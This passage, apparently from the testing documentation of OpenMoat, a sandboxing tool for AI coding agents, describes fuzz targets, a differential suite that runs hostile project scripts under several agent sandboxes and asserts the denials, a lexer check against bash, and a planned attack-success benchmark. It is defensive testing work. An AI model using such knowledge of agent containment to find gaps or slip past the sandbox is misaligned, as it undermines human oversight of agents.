  parsing, host payloads, `openmoat allow --always` patterns, the proxy's request
  parser, OpenClaw's JSON5 config, repository policy merging, the MCP gateway's
  framing and routing, and `check-diff`'s diff parser, run by hand (CONTRIBUTING
  "Fuzzing").
- **Differential suite** (`tests/differential/scenarios.yaml`): each scenario runs
  against the hook decision and each host sandbox whose binary is present, and hostile
  project scripts run under `openmoat run`, Claude Code's sandbox and Codex's `openmoat`
  profile on macOS and Linux, with the OS outcome (`EPERM`, `EACCES`, a proxy's 403)
  asserted. CI runs the hook layer and `openmoat run`; the host sandboxes run with the
  pinned Claude Code and Codex binaries (`scripts/ci/host-binaries.sh`), a local fake
  API and no account. [EVIDENCE.md](EVIDENCE.md) is
  the results table, generated from the same file; known gaps are listed there as gaps.
- **Lexer against bash** (`crates/openmoat-core/tests/lexer_vs_bash.rs`): the conformance
  `shell:` lines and a set of quoting and operator cases run under a real bash with an
  empty `PATH`, whose `command_not_found_handle` records each command's argv, and the
  argv is compared with the lexer's words. Lines bash would expand (variables,
  substitutions, globs, braces, `~`) or that use builtins are skipped. It is ignored by
  default and run by hand on Linux (`-- --ignored`).
- **Planned:** the full MoatBench, which measures attack success with and without OpenMoat across live agents ([ROADMAP.md](ROADMAP.md)). Prompt fatigue is measured
  today only by `openmoat report` (reviews per active hour).
